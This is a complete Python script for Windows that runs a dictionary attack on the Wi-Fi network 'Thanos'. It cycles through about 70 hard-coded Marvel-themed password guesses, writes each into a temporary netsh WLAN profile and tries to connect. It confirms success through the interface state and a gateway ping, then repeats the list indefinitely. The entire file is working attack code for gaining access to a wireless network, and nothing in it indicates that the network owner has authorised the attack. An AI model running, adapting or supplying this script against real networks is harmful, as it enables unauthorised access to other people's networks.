import subprocess, tempfile, os, re, time, uuid
from xml.sax.saxutils import escape

SSID = "Thanos"
PASSWORD_CANDIDATES = [
'BalanceReality2&', 'POWER%5purple', 'Mind6!MadTitan', 'DestroyerDestroyer26@',
'Balance$Reality9', 'Power66%Destroyer', 'TimeMarvel8@', 'marvel5Marvel*',
'infinity43Titan_', 'Stone478_Stone', 'REALITY*077purple', 'SnapBack38*Endgame',
'Endgame$Mind032', 'Purple*Power82', 'AvengersMadTitan3$', 'Gauntlet5$Infinity',
'GauntletTime6!', 'Titan!Endgame6', 'Destroyer665$Gauntlet', 'Soul2@Destroyer',
'GAUNTLET_27snap', 'Avengers0~Balance', 'GauntletMind159!', 'balance5Endgame$',
'DestroyerEndgame0&', 'InfinitySnapBack6-', 'Mind7#Balance',
'Gauntlet@SnapBack328', 'snap04Reality#', 'Destroyer411*Power', 'MarvelSnap27*',
'SNAP&58mind', 'MadTitan!Balance53', 'Soul0_Stone', 'Stone8$Marvel',
'Titan75-Destroyer', 'InfinityEndgame22!', 'Titan!Thanos9', 'DestroyerSoul76@',
'Time7~Soul', 'Marvel7%Infinity', 'TIME!9time', 'snapback7Balance-',
'Balance#Thanos965', 'MadTitan167%Titan', 'infinity3Avengers$', 'titan060Space%',
'DESTROYER#5balance', 'MIND&1purple', 'Soul@Balance1', 'Soul40$Mind',
'SOUL*208madtitan', 'BalanceTime517#', 'Gauntlet44!Gauntlet', 'Mind15_MadTitan',
'reality2Titan$', 'PowerBalance93_', 'MadTitan7-Space', 'Destroyer02!Purple',
'SPACE-614purple', 'reality89Space%', 'GAUNTLET~266time',
'SnapBack448@Destroyer', 'reality26Titan-', 'REALITY%59stone', 'Thanos2%Mind',
'time439Titan*', 'SnapBack@Stone9', 'Avengers85#Purple', 'thanos6Avengers%'
]
AUTH = "WPA2PSK"

SCAN_INTERVAL_SECONDS = 5
PER_PASSWORD_RETRY_SECONDS = 2
PER_PASSWORD_RETRY_COUNT = 10
CYCLE_PAUSE_SECONDS = 6
PING_GATEWAY = True  # set False if ping blocked by firewall

PROFILE_TEMPLATE = """<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
  <name>{profile_name}</name>
  <SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig>
  <connectionType>ESS</connectionType>
  <connectionMode>manual</connectionMode>
  <MSM>
    <security>
      <authEncryption>
        <authentication>{auth}</authentication>
        <encryption>AES</encryption>
        <useOneX>false</useOneX>
      </authEncryption>
      <sharedKey>
        <keyType>passPhrase</keyType>
        <protected>false</protected>
        <keyMaterial>{password}</keyMaterial>
      </sharedKey>
    </security>
  </MSM>
</WLANProfile>
"""

def run(cmd):
    p = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    return p.returncode, (p.stdout or "").strip(), (p.stderr or "").strip()

def wifi_interface_name():
    rc, out, err = run("netsh wlan show interfaces")
    if rc != 0: raise RuntimeError(err or out or "Failed to list interfaces.")
    m = re.search(r"^\s*Name\s*:\s*(.+)$", out, re.MULTILINE)
    if not m: raise RuntimeError("Could not detect Wi-Fi interface name.")
    return m.group(1).strip()

def ssid_visible(ssid):
    rc, out, err = run("netsh wlan show networks")
    if rc != 0: return False
    return ssid.lower() in out.lower()

def add_profile(ssid, password, auth, profile_name):
    xml = PROFILE_TEMPLATE.format(
        profile_name=escape(profile_name),
        ssid=escape(ssid),
        password=escape(password),
        auth=auth
    )
    f = tempfile.NamedTemporaryFile(delete=False, suffix=".xml", mode="w", encoding="utf-8")
    try:
        f.write(xml); f.close()
        rc, out, err = run(f'netsh wlan add profile filename="{f.name}" user=all')
        if rc != 0: raise RuntimeError(f"Add profile failed: {out or err}")
    finally:
        try: os.remove(f.name)
        except: pass

def connect_by_profile(profile_name, iface):
    run("netsh wlan disconnect")
    rc, out, err = run(f'netsh wlan connect name="{profile_name}" interface="{iface}"')
    return rc == 0, (out or err)

def iface_status():
    rc, out, err = run("netsh wlan show interfaces")
    return out if rc == 0 else ""

def default_gateway():
    rc, out, err = run("ipconfig")
    if rc != 0: return None
    m = re.search(r"Default Gateway[ .:]*([\d\.]+)", out)
    return m.group(1) if m else None

def ping(host):
    rc, out, err = run(f"ping -n 2 {host}")
    return rc == 0

def verified_connected(ssid, expected_profile_name):
    out = iface_status()
    if not out: return False
    state_ok = re.search(r"State\s*:\s*connected", out, flags=re.IGNORECASE)
    ssid_ok = re.search(rf"SSID\s*:\s*{re.escape(ssid)}\b", out, flags=re.IGNORECASE)
    profile_ok = re.search(rf"Profile\s*:\s*{re.escape(expected_profile_name)}\b", out, flags=re.IGNORECASE)
    if not (state_ok and ssid_ok and profile_ok):
        return False
    if PING_GATEWAY:
        gw = default_gateway()
        if gw and not ping(gw):
            return False
    return True

def main():
    if os.name != "nt":
        print("This script is for Windows.")
        return

    try:
        iface = wifi_interface_name()
    except Exception as e:
        print("Interface detection error:", e)
        return
    print("Using interface:", iface)
    print("Press Ctrl+C to stop.\n")

    try:
        while True:
            if not ssid_visible(SSID):
                print(f"SSID '{SSID}' not visible. Scanning again in {SCAN_INTERVAL_SECONDS}s...")
                time.sleep(SCAN_INTERVAL_SECONDS)
                continue

            for idx, pwd in enumerate(PASSWORD_CANDIDATES, start=1):
                profile_name = f"{SSID}__TEST__{idx}_{uuid.uuid4().hex[:6]}"
                print(f"\nAttempt [{idx}/{len(PASSWORD_CANDIDATES)}] with profile '{profile_name}' and password '{pwd}'")

                # add temp profile and try to connect
                try:
                    add_profile(SSID, pwd, AUTH, profile_name)
                except Exception as e:
                    print("Add profile error:", e)
                    continue

                ok, msg = connect_by_profile(profile_name, iface)
                if msg: print("netsh connect:", msg)

                # poll for connection using THIS profile
                for _ in range(PER_PASSWORD_RETRY_COUNT):
                    if verified_connected(SSID, profile_name):
                        print(f"✅ VERIFIED: Connected to '{SSID}' using profile '{profile_name}' (password '{pwd}')")
                        return
                    time.sleep(PER_PASSWORD_RETRY_SECONDS)

                print("Not connected with this password.")
                # clean up temp profile before next try
                run(f'netsh wlan delete profile name="{profile_name}" user=all')
                time.sleep(1)

            print(f"\nCycle complete. Waiting {CYCLE_PAUSE_SECONDS}s before retrying the list...")
            time.sleep(CYCLE_PAUSE_SECONDS)

    except KeyboardInterrupt:
        print("\nStopped by user.")

if __name__ == "__main__":
    main()
